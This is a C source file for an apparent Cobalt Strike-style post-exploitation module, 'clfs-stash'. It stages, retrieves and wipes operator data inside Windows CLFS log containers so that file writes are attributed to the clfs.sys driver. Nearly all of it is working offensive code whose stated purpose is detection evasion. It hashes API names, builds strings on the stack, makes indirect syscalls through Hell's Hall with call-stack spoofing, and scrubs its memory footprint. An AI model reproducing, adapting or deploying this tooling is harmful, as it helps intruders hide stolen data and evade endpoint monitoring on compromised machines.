/*
 * clfs-stash -- CLFS (Common Log File System) based covert data staging.
 *
 * Novel primitive chain:
 *
 *   Data is written into a CLFS log container via the user-mode clfsw32.dll
 *   API surface.  Container disk I/O is performed by the clfs.sys kernel
 *   driver, not the calling process.  Minifilter IRP_MJ_WRITE attribution
 *   points to clfs.sys / SYSTEM context, decoupling file writes from the
 *   operator process's I/O profile.  Container content is an opaque CLFS
 *   binary format -- standard file inspection tools do not parse it for
 *   plaintext data extraction.
 *
 *   The read path retrieves records from an existing CLFS log via the
 *   same API surface, reconstructing the original payload byte-for-byte
 *   across chunked records.
 *
 *   Cleanup path atomically removes both the .blf metadata file and all
 *   container data files via a single DeleteLogFile call.
 *
 * All module/export resolution via PEB walk + DJB2 hash (zero string
 * residue for NT APIs).  clfsw32.dll loaded via stack-constructed name.
 * NT syscalls dispatched via Hell's Hall + indirect gadget + spoof.
 *
 * Args (operator):
 *   1. short:    mode (0=stash, 1=retrieve, 2=clean)
 *   2. z-string: log name prefix (directory\basename, no extension)
 *   3. b-binary: payload data (stash mode only)
 *
 * x64 only.
 */

#include <windows.h>

#ifdef TEST
#  undef DECLSPEC_IMPORT
#  define DECLSPEC_IMPORT
#endif

#include "beacon.h"

#ifndef _NTSTATUS_DEFINED
typedef LONG NTSTATUS;
#define _NTSTATUS_DEFINED
#endif

/* ======================================================================
 * Infrastructure headers (order matters: resolve -> spoof -> syscall)
 * ====================================================================== */

#include "resolve.h"
#include "spoof.h"
#include "syscall.h"

/* ======================================================================
 * DJB2 hash constants
 * ====================================================================== */

/* Modules */
#define H_CLFSW32_DLL                   0x00cdd193u

/* kernel32 exports */
#define H_LoadLibraryW                  0x5fbff111u
#define H_FreeLibrary                   0x30eece3cu
/* ntdll heap exports (HeapAlloc/HeapFree forward to these in Win10/11) */
#define H_RtlAllocateHeap               0xc0b381dau
#define H_RtlFreeHeap                   0x70ba71d7u

/* kernelbase export (not forwarded) */
#define H_GetProcessHeap                0xc6580d02u

/* CLFS exports (clfsw32.dll) */
#define H_CreateLogFile                 0x07d1cafbu
#define H_AddLogContainer               0x468120b3u
#define H_CreateLogMarshallingArea      0x308f8e26u
#define H_DeleteLogMarshallingArea      0x3ba9e9a5u
#define H_ReserveAndAppendLog           0xc83c246eu
#define H_FlushLogBuffers               0x63a4d7f6u
#define H_ReadLogRecord                 0x0a7fc102u
#define H_ReadNextLogRecord             0xf12a6f81u
#define H_TerminateReadLog              0xdb533b2cu
#define H_DeleteLogFile                 0x90884fdau
#define H_GetLogFileInformation         0x76d30f4du

/* ======================================================================
 * CLFS type definitions
 *
 * Defined locally to avoid pulling clfsw32.h SDK dependency.
 * Layouts verified against MS-CLFS specification and runtime testing
 * on Windows 11 Build 29716.
 * ====================================================================== */

typedef ULONG CLS_RECORD_TYPE;

typedef struct _CLS_LSN {
    ULONGLONG Internal;
} CLS_LSN, *PCLS_LSN;

typedef struct _CLS_INFORMATION {
    LONGLONG  TotalAvailable;
    LONGLONG  CurrentAvailable;
    LONGLONG  TotalReservation;
    ULONGLONG BaseFileSize;
    ULONGLONG ContainerSize;
    ULONG     TotalContainers;
    ULONG     FreeContainers;
    ULONG     TotalClients;
    ULONG     Attributes;
    ULONG     FlushThreshold;
    ULONG     SectorSize;
    CLS_LSN   MinArchiveTailLsn;
    CLS_LSN   BaseLsn;
    CLS_LSN   LastFlushedLsn;
    CLS_LSN   LastLsn;
    CLS_LSN   RestartLsn;
    GUID      Identity;
} CLS_INFORMATION, *PCLS_INFORMATION;

typedef struct _CLFS_LOG_ENTRY {
    PVOID     Buffer;
    ULONG     ByteLength;
} CLFS_LOG_ENTRY, *PCLFS_LOG_ENTRY;

#define CLFS_FLAG_FORCE_FLUSH       0x00000001u
#define CLS_CONTEXT_FORWARD         3

#ifndef GENERIC_READ
#define GENERIC_READ                0x80000000u
#endif
#ifndef GENERIC_WRITE
#define GENERIC_WRITE               0x40000000u
#endif

/* ======================================================================
 * Function pointer typedefs for clfsw32.dll exports
 * ====================================================================== */

typedef HANDLE (WINAPI *FN_CreateLogFile)(
    LPCWSTR pszLogFileName, DWORD dwDesiredAccess,
    DWORD dwShareMode, LPSECURITY_ATTRIBUTES lpsa,
    DWORD dwCreateDisposition, DWORD dwFlagsAndAttributes);

typedef BOOL (WINAPI *FN_AddLogContainer)(
    HANDLE hLog, PULONGLONG pcbContainer,
    LPWSTR pwszContainerPath, PVOID pReserved);

typedef BOOL (WINAPI *FN_CreateLogMarshallingArea)(
    HANDLE hLog, PVOID pfnAllocBuffer, PVOID pfnFreeBuffer,
    PVOID pvAllocContext, ULONG cbMarshalBuffer,
    ULONG cMaxWriteBuffers, ULONG cMaxReadBuffers,
    PVOID *ppvMarshal);

typedef BOOL (WINAPI *FN_DeleteLogMarshallingArea)(
    PVOID pvMarshal);

typedef BOOL (WINAPI *FN_ReserveAndAppendLog)(
    PVOID pvMarshal, PCLFS_LOG_ENTRY rgWriteEntries,
    ULONG cWriteEntries, PCLS_LSN plsnUndoNext,
    PCLS_LSN plsnPrevious, ULONG cReserveRecords,
    LONGLONG *rgcbReservation, ULONG fFlags,
    PCLS_LSN plsn, PVOID pOverlapped);

typedef BOOL (WINAPI *FN_FlushLogBuffers)(
    PVOID pvMarshal, PVOID pOverlapped);

typedef BOOL (WINAPI *FN_ReadLogRecord)(
    PVOID pvMarshal, PCLS_LSN plsnFirst,
    CLS_RECORD_TYPE eContextMode, PVOID *ppvReadBuffer,
    PULONG pcbReadBuffer, PULONG peRecordType,
    PCLS_LSN plsnUndoNext, PCLS_LSN plsnPrevious,
    PVOID *ppvReadContext, PVOID pOverlapped);

typedef BOOL (WINAPI *FN_ReadNextLogRecord)(
    PVOID pvReadContext, PVOID *ppvBuffer,
    PULONG pcbBuffer, PULONG peRecordType,
    PVOID pUserLsn, PCLS_LSN plsnUndoNext,
    PCLS_LSN plsnPrevious, PCLS_LSN plsnRecord,
    PVOID pOverlapped);

typedef BOOL (WINAPI *FN_TerminateReadLog)(
    PVOID pvReadContext);

typedef BOOL (WINAPI *FN_DeleteLogFile)(
    LPCWSTR pszLogFileName, PVOID pvReserved);

typedef BOOL (WINAPI *FN_GetLogFileInformation)(
    HANDLE hLog, PCLS_INFORMATION pinfoBuffer,
    PULONG pcbBuffer);

/* kernel32 */
typedef HMODULE (WINAPI *FN_LoadLibraryW)(LPCWSTR);
typedef BOOL    (WINAPI *FN_FreeLibrary)(HMODULE);
typedef HANDLE  (WINAPI *FN_GetProcessHeap)(void);
typedef LPVOID  (NTAPI *FN_RtlAllocateHeap)(HANDLE, ULONG, SIZE_T);
typedef BOOLEAN (NTAPI *FN_RtlFreeHeap)(HANDLE, ULONG, LPVOID);

/* ======================================================================
 * Resolved API table (populated at init)
 * ====================================================================== */

static struct {
    FN_CreateLogFile            pCreateLogFile;
    FN_AddLogContainer          pAddLogContainer;
    FN_CreateLogMarshallingArea pCreateLogMarshallingArea;
    FN_DeleteLogMarshallingArea pDeleteLogMarshallingArea;
    FN_ReserveAndAppendLog      pReserveAndAppendLog;
    FN_FlushLogBuffers          pFlushLogBuffers;
    FN_ReadLogRecord            pReadLogRecord;
    FN_ReadNextLogRecord        pReadNextLogRecord;
    FN_TerminateReadLog         pTerminateReadLog;
    FN_DeleteLogFile            pDeleteLogFile;
    FN_GetLogFileInformation    pGetLogFileInformation;
    FN_FreeLibrary              pFreeLibrary;
    FN_GetProcessHeap           pGetProcessHeap;
    FN_RtlAllocateHeap          pRtlAllocateHeap;
    FN_RtlFreeHeap              pRtlFreeHeap;
} g_api;

/* cli4bofs EAX zeroing -- volatile prevents dead-store elimination. */
static volatile int g_init = 1;

/* ======================================================================
 * Helpers
 * ====================================================================== */

/* Byte-by-byte copy -- no CRT memcpy dependency. */
static void bof_cpy(volatile BYTE *dst, const BYTE *src, SIZE_T n)
{
    SIZE_T i;
    for (i = 0; i < n; i++) dst[i] = src[i];
}

/* Byte-by-byte zero. */
static void bof_zero(volatile BYTE *dst, SIZE_T n)
{
    SIZE_T i;
    for (i = 0; i < n; i++) dst[i] = 0;
}

/*
 * Build "log:<path>" wide string from operator-supplied DOS path.
 * CLFS requires the "log:" prefix for CreateLogFile.
 * Returns wide-char count (excluding NUL), or 0 on failure.
 */
static int build_log_path(const char *path, int pathLen,
                          wchar_t *buf, int bufMax)
{
    int i, pos = 0;
    /* "log:" prefix */
    if (bufMax < 6) return 0;
    buf[pos++] = L'l';
    buf[pos++] = L'o';
    buf[pos++] = L'g';
    buf[pos++] = L':';
    for (i = 0; i < pathLen && path[i] && pos < bufMax - 1; i++)
        buf[pos++] = (wchar_t)(unsigned char)path[i];
    buf[pos] = L'\0';
    return pos;
}

/*
 * Build container path: "<path>_ctr" wide string.
 * Container is the actual data store file alongside the .blf.
 */
static int build_ctr_path(const char *path, int pathLen,
                          wchar_t *buf, int bufMax)
{
    int i, pos = 0;
    for (i = 0; i < pathLen && path[i] && pos < bufMax - 5; i++)
        buf[pos++] = (wchar_t)(unsigned char)path[i];
    buf[pos++] = L'_';
    buf[pos++] = L'c';
    buf[pos++] = L't';
    buf[pos++] = L'r';
    buf[pos] = L'\0';
    return pos;
}

/* ======================================================================
 * resolve_clfs -- load clfsw32.dll and resolve all CLFS exports.
 * Returns the HMODULE on success, NULL on failure.
 * ====================================================================== */

static HMODULE resolve_clfs(PVOID k32base, PVOID ntdll_base)
{
    FN_LoadLibraryW pLoad;
    HMODULE         hClfs;
    PVOID           clfsBase;
    PVOID           kbBase;

    /* Stack-construct L"clfsw32.dll" -- no string residue in .rdata. */
    wchar_t dllName[12];
    dllName[0]  = L'c';  dllName[1]  = L'l';  dllName[2]  = L'f';
    dllName[3]  = L's';  dllName[4]  = L'w';  dllName[5]  = L'3';
    dllName[6]  = L'2';  dllName[7]  = L'.';  dllName[8]  = L'd';
    dllName[9]  = L'l';  dllName[10] = L'l';  dllName[11] = L'\0';

    /* Resolve LoadLibraryW from kernel32. */
    pLoad = (FN_LoadLibraryW)resolve_export(k32base, H_LoadLibraryW);
    if (!pLoad) return NULL;

    /* Resolve FreeLibrary for cleanup. */
    g_api.pFreeLibrary = (FN_FreeLibrary)resolve_export(k32base, H_FreeLibrary);

    /* Resolve heap APIs: GetProcessHeap from kernelbase (not forwarded).
     * HeapAlloc/HeapFree are forwarded to ntdll in both kernel32 and
     * kernelbase, so resolve the actual implementations directly:
     * RtlAllocateHeap and RtlFreeHeap from ntdll.dll. */
    kbBase = resolve_module(H_KERNELBASE_DLL);
    if (kbBase)
        g_api.pGetProcessHeap = (FN_GetProcessHeap)resolve_export(kbBase, H_GetProcessHeap);
    if (!g_api.pGetProcessHeap)
        g_api.pGetProcessHeap = (FN_GetProcessHeap)resolve_export(k32base, H_GetProcessHeap);

    g_api.pRtlAllocateHeap = (FN_RtlAllocateHeap)resolve_export(ntdll_base, H_RtlAllocateHeap);
    g_api.pRtlFreeHeap     = (FN_RtlFreeHeap)resolve_export(ntdll_base, H_RtlFreeHeap);

    /* Load clfsw32.dll (adds to PEB module list). */
    hClfs = pLoad(dllName);
    if (!hClfs) return NULL;

    clfsBase = (PVOID)hClfs;

    /* Resolve all 11 CLFS exports via DJB2 hash -- zero string residue. */
    g_api.pCreateLogFile =
        (FN_CreateLogFile)resolve_export(clfsBase, H_CreateLogFile);
    g_api.pAddLogContainer =
        (FN_AddLogContainer)resolve_export(clfsBase, H_AddLogContainer);
    g_api.pCreateLogMarshallingArea =
        (FN_CreateLogMarshallingArea)resolve_export(clfsBase, H_CreateLogMarshallingArea);
    g_api.pDeleteLogMarshallingArea =
        (FN_DeleteLogMarshallingArea)resolve_export(clfsBase, H_DeleteLogMarshallingArea);
    g_api.pReserveAndAppendLog =
        (FN_ReserveAndAppendLog)resolve_export(clfsBase, H_ReserveAndAppendLog);
    g_api.pFlushLogBuffers =
        (FN_FlushLogBuffers)resolve_export(clfsBase, H_FlushLogBuffers);
    g_api.pReadLogRecord =
        (FN_ReadLogRecord)resolve_export(clfsBase, H_ReadLogRecord);
    g_api.pReadNextLogRecord =
        (FN_ReadNextLogRecord)resolve_export(clfsBase, H_ReadNextLogRecord);
    g_api.pTerminateReadLog =
        (FN_TerminateReadLog)resolve_export(clfsBase, H_TerminateReadLog);
    g_api.pDeleteLogFile =
        (FN_DeleteLogFile)resolve_export(clfsBase, H_DeleteLogFile);
    g_api.pGetLogFileInformation =
        (FN_GetLogFileInformation)resolve_export(clfsBase, H_GetLogFileInformation);

    /* Verify all resolved. */
    if (!g_api.pCreateLogFile   || !g_api.pAddLogContainer  ||
        !g_api.pCreateLogMarshallingArea || !g_api.pDeleteLogMarshallingArea ||
        !g_api.pReserveAndAppendLog      || !g_api.pFlushLogBuffers         ||
        !g_api.pReadLogRecord   || !g_api.pReadNextLogRecord ||
        !g_api.pTerminateReadLog || !g_api.pDeleteLogFile   ||
        !g_api.pGetLogFileInformation ||
        !g_api.pGetProcessHeap  || !g_api.pRtlAllocateHeap || !g_api.pRtlFreeHeap) {
        if (g_api.pFreeLibrary) g_api.pFreeLibrary(hClfs);
        return NULL;
    }

    return hClfs;
}

/* ======================================================================
 * STASH (write) path
 *
 * 1. CreateLogFile (OPEN_ALWAYS) -> .blf metadata
 * 2. AddLogContainer -> data file (<path>_ctr)
 * 3. CreateLogMarshallingArea
 * 4. Chunk data into 512KB records via ReserveAndAppendLog
 * 5. FlushLogBuffers -> commit
 * 6. DeleteLogMarshallingArea -> release (MUST before CloseHandle)
 * 7. CloseHandle (via NtClose indirect syscall)
 *
 * Container write I/O is attributed to clfs.sys / SYSTEM context.
 * ====================================================================== */

#define CHUNK_SIZE          (512 * 1024)    /* 512 KB per record        */
#define CONTAINER_SIZE_MIN  (4 * 1024 * 1024) /* 4 MB minimum container */
#define MARSHAL_BUF_DEFAULT (1024 * 1024)   /* 1 MB default marshalling */

static int do_stash(SC_ENTRY *sc_cl, const char *data, int dataLen,
                    wchar_t *logPath, wchar_t *ctrPath)
{
    HANDLE   hLog    = INVALID_HANDLE_VALUE;
    PVOID    marshal = NULL;
    int      offset  = 0;
    int      chunks  = 0;
    BOOL     ok;

    ULONGLONG containerSize;
    ULONG     marshalBuf;
    CLS_LSN   lsn;

    /* Step 1: Create log file. */
    hLog = g_api.pCreateLogFile(
        logPath,
        GENERIC_WRITE | GENERIC_READ,
        0,     /* exclusive access */
        NULL,  /* security */
        4,     /* OPEN_ALWAYS */
        0);    /* flags */
    if (hLog == INVALID_HANDLE_VALUE) {
        BeaconPrintf(CALLBACK_ERROR, "e1: log create");
        return 0;
    }

    /* Step 2: Add container -- size = max(4MB, dataLen * 4). */
    containerSize = CONTAINER_SIZE_MIN;
    if ((ULONGLONG)dataLen * 4 > containerSize)
        containerSize = (ULONGLONG)dataLen * 4;
    /* Round up to 512KB boundary (CLFS requirement). */
    containerSize = (containerSize + 0x7FFFF) & ~(ULONGLONG)0x7FFFF;

    ok = g_api.pAddLogContainer(hLog, &containerSize, ctrPath, NULL);
    if (!ok) {
        BeaconPrintf(CALLBACK_ERROR, "e2: container");
        goto stash_fail;
    }

    /* Step 3: Create marshalling area.
     * marshalBuf: 1MB for data <= 512KB, else (dataLen*2 + 512KB) capped 8MB. */
    marshalBuf = MARSHAL_BUF_DEFAULT;
    if (dataLen > CHUNK_SIZE) {
        marshalBuf = (ULONG)((ULONGLONG)dataLen * 2 + CHUNK_SIZE);
        if (marshalBuf > 8 * 1024 * 1024)
            marshalBuf = 8 * 1024 * 1024;
    }

    ok = g_api.pCreateLogMarshallingArea(
        hLog, NULL, NULL, NULL,
        marshalBuf,
        4,  /* cMaxWriteBuffers */
        2,  /* cMaxReadBuffers  */
        &marshal);
    if (!ok || !marshal) {
        BeaconPrintf(CALLBACK_ERROR, "e3: marshal");
        goto stash_fail;
    }

    /* Step 4: Write data in chunks via ReserveAndAppendLog. */
    while (offset < dataLen) {
        CLFS_LOG_ENTRY entry;
        int thisChunk = dataLen - offset;
        if (thisChunk > CHUNK_SIZE)
            thisChunk = CHUNK_SIZE;

        entry.Buffer     = (PVOID)(data + offset);
        entry.ByteLength = (ULONG)thisChunk;

        bof_zero((volatile BYTE *)&lsn, sizeof(lsn));
        ok = g_api.pReserveAndAppendLog(
            marshal, &entry, 1,
            NULL, NULL,     /* undo/prev LSN */
            0, NULL,        /* reservations  */
            CLFS_FLAG_FORCE_FLUSH,
            &lsn, NULL);
        if (!ok) {
            /* Retry with half chunk on failure (adaptive). */
            if (thisChunk > 1024) {
                thisChunk = thisChunk / 2;
                entry.ByteLength = (ULONG)thisChunk;
                ok = g_api.pReserveAndAppendLog(
                    marshal, &entry, 1,
                    NULL, NULL, 0, NULL,
                    CLFS_FLAG_FORCE_FLUSH,
                    &lsn, NULL);
            }
            if (!ok) {
                BeaconPrintf(CALLBACK_ERROR, "e4: append @ %d", offset);
                goto stash_fail;
            }
        }

        offset += thisChunk;
        chunks++;
    }

    /* Step 5: Flush. */
    g_api.pFlushLogBuffers(marshal, NULL);

    /* Step 6: Teardown marshalling area BEFORE closing log handle.
     * Skipping this causes ERROR_SHARING_VIOLATION on reopen. */
    g_api.pDeleteLogMarshallingArea(marshal);
    marshal = NULL;

    /* Step 7: Close via indirect syscall. */
    ISYSCALL1(sc_cl, hLog);
    hLog = INVALID_HANDLE_VALUE;

    BeaconPrintf(CALLBACK_OUTPUT, "S %d %d", dataLen, chunks);
    return 1;

stash_fail:
    if (marshal) g_api.pDeleteLogMarshallingArea(marshal);
    if (hLog != INVALID_HANDLE_VALUE) ISYSCALL1(sc_cl, hLog);
    return 0;
}

/* ======================================================================
 * RETRIEVE (read) path
 *
 * 1. CreateLogFile (OPEN_EXISTING)
 * 2. GetLogFileInformation -> BaseLsn
 * 3. CreateLogMarshallingArea (read-only: 0 write buffers)
 * 4. ReadLogRecord (BaseLsn, forward context)
 * 5. Loop ReadNextLogRecord until ERROR_HANDLE_EOF
 * 6. Output reassembled data via BeaconOutput
 * 7. Cleanup
 *
 * Container read I/O is likewise attributed to clfs.sys.
 * ====================================================================== */

#define MAX_RETRIEVE_SIZE   (16 * 1024 * 1024)  /* 16 MB safety cap */

static int do_retrieve(SC_ENTRY *sc_cl, wchar_t *logPath)
{
    HANDLE   hLog    = INVALID_HANDLE_VALUE;
    PVOID    marshal = NULL;
    PVOID    readCtx = NULL;
    BOOL     ok;

    CLS_INFORMATION logInfo;
    ULONG           infoSize;
    ULONG           marshalBuf;

    /* Reassembly buffer (on heap, freed at end). */
    char   *outBuf  = NULL;
    int     outOff  = 0;
    int     outCap  = 0;
    int     records = 0;

    PVOID   recBuf  = NULL;
    ULONG   recSize = 0;
    ULONG   recType = 0;
    CLS_LSN undoLsn, prevLsn, recLsn;

    /* Step 1: Open existing log. */
    hLog = g_api.pCreateLogFile(
        logPath,
        GENERIC_WRITE | GENERIC_READ,
        0, NULL,
        3,  /* OPEN_EXISTING */
        0);
    if (hLog == INVALID_HANDLE_VALUE) {
        BeaconPrintf(CALLBACK_ERROR, "e1: open log");
        return 0;
    }

    /* Step 2: Get log info -> BaseLsn for read start position. */
    bof_zero((volatile BYTE *)&logInfo, sizeof(logInfo));
    infoSize = sizeof(logInfo);
    ok = g_api.pGetLogFileInformation(hLog, &logInfo, &infoSize);
    if (!ok) {
        BeaconPrintf(CALLBACK_ERROR, "e2: log info");
        goto retrieve_fail;
    }

    /* Step 3: Create marshalling area (read-only). */
    marshalBuf = MARSHAL_BUF_DEFAULT;
    ok = g_api.pCreateLogMarshallingArea(
        hLog, NULL, NULL, NULL,
        marshalBuf,
        0,  /* cMaxWriteBuffers = 0 (read only) */
        4,  /* cMaxReadBuffers */
        &marshal);
    if (!ok || !marshal) {
        BeaconPrintf(CALLBACK_ERROR, "e3: marshal");
        goto retrieve_fail;
    }

    /* Step 4: Read first record at BaseLsn. */
    bof_zero((volatile BYTE *)&undoLsn, sizeof(undoLsn));
    bof_zero((volatile BYTE *)&prevLsn, sizeof(prevLsn));
    ok = g_api.pReadLogRecord(
        marshal, &logInfo.BaseLsn,
        CLS_CONTEXT_FORWARD,
        &recBuf, &recSize, &recType,
        &undoLsn, &prevLsn,
        &readCtx, NULL);
    if (!ok) {
        BeaconPrintf(CALLBACK_ERROR, "e4: first read");
        goto retrieve_fail;
    }

    /* Initial output buffer allocation. */
    outCap = (recSize > CHUNK_SIZE) ? (int)(recSize * 4) : CHUNK_SIZE * 4;
    if (outCap > MAX_RETRIEVE_SIZE) outCap = MAX_RETRIEVE_SIZE;
    outBuf = (char *)g_api.pRtlAllocateHeap(g_api.pGetProcessHeap(), 0, (SIZE_T)outCap);
    if (!outBuf) {
        BeaconPrintf(CALLBACK_ERROR, "e5: alloc");
        goto retrieve_fail;
    }

    /* Copy first record. */
    if (recSize > 0 && recBuf) {
        if ((int)recSize > outCap) {
            BeaconPrintf(CALLBACK_ERROR, "e5: oversized record");
            goto retrieve_fail;
        }
        bof_cpy((volatile BYTE *)(outBuf + outOff), (const BYTE *)recBuf, recSize);
        outOff += (int)recSize;
        records++;
    }

    /* Step 5: Read subsequent records until EOF. */
    for (;;) {
        bof_zero((volatile BYTE *)&recLsn, sizeof(recLsn));
        bof_zero((volatile BYTE *)&undoLsn, sizeof(undoLsn));
        bof_zero((volatile BYTE *)&prevLsn, sizeof(prevLsn));
        recBuf  = NULL;
        recSize = 0;

        ok = g_api.pReadNextLogRecord(
            readCtx, &recBuf, &recSize, &recType,
            NULL, &undoLsn, &prevLsn, &recLsn, NULL);
        if (!ok) break;  /* ERROR_HANDLE_EOF or other terminal */

        if (recSize > 0 && recBuf) {
            /* Grow buffer if needed. */
            if (outOff + (int)recSize > outCap) {
                int newCap = outCap * 2;
                char *newBuf;
                if (newCap > MAX_RETRIEVE_SIZE) newCap = MAX_RETRIEVE_SIZE;
                if (outOff + (int)recSize > newCap) {
                    BeaconPrintf(CALLBACK_ERROR, "e6: too large");
                    goto retrieve_fail;
                }
                newBuf = (char *)g_api.pRtlAllocateHeap(g_api.pGetProcessHeap(), 0, (SIZE_T)newCap);
                if (!newBuf) {
                    BeaconPrintf(CALLBACK_ERROR, "e6: realloc");
                    goto retrieve_fail;
                }
                bof_cpy((volatile BYTE *)newBuf, (const BYTE *)outBuf, (SIZE_T)outOff);
                g_api.pRtlFreeHeap(g_api.pGetProcessHeap(), 0, outBuf);
                outBuf = newBuf;
                outCap = newCap;
            }
            bof_cpy((volatile BYTE *)(outBuf + outOff), (const BYTE *)recBuf, recSize);
            outOff += (int)recSize;
            records++;
        }
    }

    /* Step 6: Terminate read context. */
    if (readCtx) {
        g_api.pTerminateReadLog(readCtx);
        readCtx = NULL;
    }

    /* Output the reassembled data. */
    if (outOff > 0 && outBuf)
        BeaconOutput(CALLBACK_OUTPUT, outBuf, outOff);

    /* Cleanup. */
    g_api.pRtlFreeHeap(g_api.pGetProcessHeap(), 0, outBuf);
    outBuf = NULL;
    g_api.pDeleteLogMarshallingArea(marshal);
    marshal = NULL;
    ISYSCALL1(sc_cl, hLog);

    BeaconPrintf(CALLBACK_OUTPUT, "R %d %d", outOff, records);
    return 1;

retrieve_fail:
    if (readCtx) g_api.pTerminateReadLog(readCtx);
    if (outBuf)  g_api.pRtlFreeHeap(g_api.pGetProcessHeap(), 0, outBuf);
    if (marshal) g_api.pDeleteLogMarshallingArea(marshal);
    if (hLog != INVALID_HANDLE_VALUE) ISYSCALL1(sc_cl, hLog);
    return 0;
}

/* ======================================================================
 * go() -- BOF entry point
 * ====================================================================== */

void go(char *args, int len)
{
#ifndef _WIN64
    (void)args; (void)len;
    BeaconPrintf(CALLBACK_ERROR, "x64 only");
    g_init = 0;
    return;
#else
    datap    parser;
    short    mode;          /* 0=stash, 1=retrieve, 2=clean          */
    char    *path    = NULL;
    int      pathLen = 0;
    char    *data    = NULL;
    int      dataLen = 0;

    PVOID    ntdll   = NULL;
    PVOID    k32base = NULL;
    HMODULE  hClfs   = NULL;

    SC_ENTRY sc_cl;         /* NtClose                               */

    wchar_t  logPath[520];  /* "log:<path>" wide string              */
    wchar_t  ctrPath[520];  /* "<path>_ctr" wide string              */

    /* ---- Null-args guard (COFFLoader passes go(NULL,0)) ------------ */
    if (!args || len < 2) {
        BeaconPrintf(CALLBACK_ERROR, "no args");
        g_init = 0; return;
    }

    /* ---- Parse args ------------------------------------------------ */
    BeaconDataParse(&parser, args, len);
    mode = BeaconDataShort(&parser);
    path = BeaconDataExtract(&parser, &pathLen);

    if (!path || pathLen <= 1) {
        BeaconPrintf(CALLBACK_ERROR, "no path");
        g_init = 0; return;
    }

    if (mode == 0) {
        data = BeaconDataExtract(&parser, &dataLen);
        if (!data || dataLen <= 0) {
            BeaconPrintf(CALLBACK_ERROR, "no data");
            g_init = 0; return;
        }
    }

    /* ---- Module resolution (PEB walk) ------------------------------ */
    ntdll   = resolve_module(H_NTDLL_DLL);
    k32base = resolve_module(H_KERNEL32_DLL);
    if (!ntdll || !k32base) {
        BeaconPrintf(CALLBACK_ERROR, "module resolve failed");
        g_init = 0; return;
    }

    /* ---- NtClose via Hell's Hall + indirect syscall ----------------- */
    if (!sc_resolve(ntdll, H_NtClose, &sc_cl)) {
        BeaconPrintf(CALLBACK_ERROR, "NT resolve failed");
        g_init = 0; return;
    }
    if (!sc_init_gadget(ntdll)) {
        BeaconPrintf(CALLBACK_ERROR, "gadget failed");
        g_init = 0; return;
    }
    init_spoof(sc_cl.fn_addr);

    /* ---- Load clfsw32.dll + resolve exports ------------------------ */
    hClfs = resolve_clfs(k32base, ntdll);
    if (!hClfs) {
        BeaconPrintf(CALLBACK_ERROR, "CLFS resolve failed");
        g_init = 0; return;
    }

    /* ---- Build log and container paths ----------------------------- */
    if (!build_log_path(path, pathLen, logPath, 520) ||
        !build_ctr_path(path, pathLen, ctrPath, 520)) {
        BeaconPrintf(CALLBACK_ERROR, "path build failed");
        goto go_cleanup;
    }

    /* ---- Dispatch by mode ------------------------------------------ */
    switch (mode) {
    case 0:  /* stash */
        do_stash(&sc_cl, data, dataLen, logPath, ctrPath);
        break;

    case 1:  /* retrieve */
        do_retrieve(&sc_cl, logPath);
        break;

    case 2:  /* clean -- remove .blf + all containers */
        if (g_api.pDeleteLogFile(logPath, NULL))
            BeaconPrintf(CALLBACK_OUTPUT, "C ok");
        else
            BeaconPrintf(CALLBACK_ERROR, "C fail");
        break;

    default:
        BeaconPrintf(CALLBACK_ERROR, "mode: 0/1/2");
        break;
    }

go_cleanup:
    /* Unload clfsw32.dll -- minimal footprint. */
    if (hClfs && g_api.pFreeLibrary)
        g_api.pFreeLibrary(hClfs);

    /* Zero the API table to prevent residue scanning. */
    bof_zero((volatile BYTE *)&g_api, sizeof(g_api));

    g_init = 0;
#endif /* _WIN64 */
}
